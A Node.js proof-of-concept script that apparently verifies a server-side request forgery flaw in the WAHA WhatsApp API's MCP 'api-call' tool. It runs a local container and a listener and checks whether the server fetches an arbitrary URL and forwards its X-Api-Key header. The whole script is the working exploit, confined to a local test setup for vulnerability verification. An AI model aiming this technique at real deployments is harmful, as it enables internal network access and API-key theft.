import { spawnSync } from "node:child_process";
import { createServer } from "node:http";
import { networkInterfaces } from "node:os";

const image = "devlikeapro/waha:latest-2026.11.1";
const containerName = `tla-verify-waha-${process.pid}`;
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const wahaPort = Number(process.env.WAHA_PORT ?? 33252);
const listenerPort = Number(process.env.WAHA_LISTENER_PORT ?? 33253);
const apiKey = "tla-verify-waha-api-key";
const base = `http://${hostAddress}:${wahaPort}`;

const docker = (args) => {
  const result = spawnSync("docker", args, { encoding: "utf8", timeout: 120000 });
  if (result.status !== 0) {
    throw new Error(`docker ${args.join(" ")} failed: ${result.stderr || result.stdout}`);
  }
  return result.stdout.trim();
};

const imageDigest = docker(["image", "inspect", image, "--format", "{{index .RepoDigests 0}}"]);
const imageCreated = docker(["image", "inspect", image, "--format", "{{.Created}}"]);

const received = [];
const listener = createServer((request, response) => {
  let body = "";
  request.on("data", (chunk) => {
    body += chunk;
  });
  request.on("end", () => {
    received.push({ method: request.method, url: request.url, headers: request.headers, body });
    response.writeHead(200, { "content-type": "application/json" });
    response.end(
      JSON.stringify({
        marker: "tla-waha-ssrf-target-reached",
        method: request.method,
        path: request.url,
      }),
    );
  });
});

await new Promise((resolveListen) => listener.listen(listenerPort, hostAddress, resolveListen));

const started = spawnSync(
  "docker",
  [
    "run",
    "-d",
    "--name",
    containerName,
    "-p",
    `${hostAddress}:${wahaPort}:3000`,
    "-e",
    `WAHA_API_KEY=${apiKey}`,
    image,
  ],
  { encoding: "utf8", timeout: 120000 },
);
if (started.status !== 0) {
  listener.close();
  throw new Error(started.stderr || started.stdout);
}

const waitUntilReady = async () => {
  const deadline = Date.now() + 60000;
  while (Date.now() < deadline) {
    try {
      const response = await fetch(`${base}/ping`);
      if (response.status === 200) return;
    } catch {}
    await new Promise((resolveWait) => setTimeout(resolveWait, 1000));
  }
  throw new Error("WAHA did not start");
};

const mcpPost = async (body, withKey) =>
  fetch(`${base}/mcp`, {
    method: "POST",
    headers: {
      Accept: "application/json, text/event-stream",
      "Content-Type": "application/json",
      ...(withKey ? { "X-Api-Key": apiKey } : {}),
    },
    body: JSON.stringify(body),
  });

try {
  await waitUntilReady();
  const unauthResponse = await mcpPost(
    {
      jsonrpc: "2.0",
      id: 1,
      method: "initialize",
      params: {
        protocolVersion: "2025-03-26",
        capabilities: {},
        clientInfo: { name: "tla-verify", version: "1" },
      },
    },
    false,
  );
  const unauthText = await unauthResponse.text();

  const initializeResponse = await mcpPost(
    {
      jsonrpc: "2.0",
      id: 1,
      method: "initialize",
      params: {
        protocolVersion: "2025-03-26",
        capabilities: {},
        clientInfo: { name: "tla-verify", version: "1" },
      },
    },
    true,
  );
  const initializeText = await initializeResponse.text();
  const serverInfo = /"serverInfo":\{[^}]+\}/.exec(initializeText)?.[0] ?? "";

  const targetUrl = `http://${hostAddress}:${listenerPort}/waha-ssrf-proof?from=mcp`;
  const callResponse = await mcpPost(
    {
      jsonrpc: "2.0",
      id: 2,
      method: "tools/call",
      params: {
        name: "api-call",
        arguments: { path: targetUrl, method: "GET" },
      },
    },
    true,
  );
  const callText = await callResponse.text();
  const callData = callText
    .split("\n")
    .find((line) => line.startsWith("data: "))
    ?.slice("data: ".length);
  const callJson = callData ? JSON.parse(callData) : null;
  const toolText = callJson?.result?.content?.[0]?.text ?? "";

  console.log(`image=${imageDigest} created=${imageCreated}`);
  console.log(`waha listening=${base} listener=http://${hostAddress}:${listenerPort}`);
  console.log(`unauth_mcp_status=${unauthResponse.status} response=${unauthText.trim()}`);
  console.log(`mcp_initialize_status=${initializeResponse.status} ${serverInfo}`);
  console.log(`mcp_api_call_status=${callResponse.status} tool_result=${toolText}`);
  console.log(
    `listener_received=${received.length} method=${received[0]?.method} url=${received[0]?.url} x_api_key=${received[0]?.headers?.["x-api-key"]}`,
  );
} finally {
  await new Promise((resolveClose) => listener.close(resolveClose));
  spawnSync("docker", ["rm", "-f", containerName], { encoding: "utf8", timeout: 60000 });
}
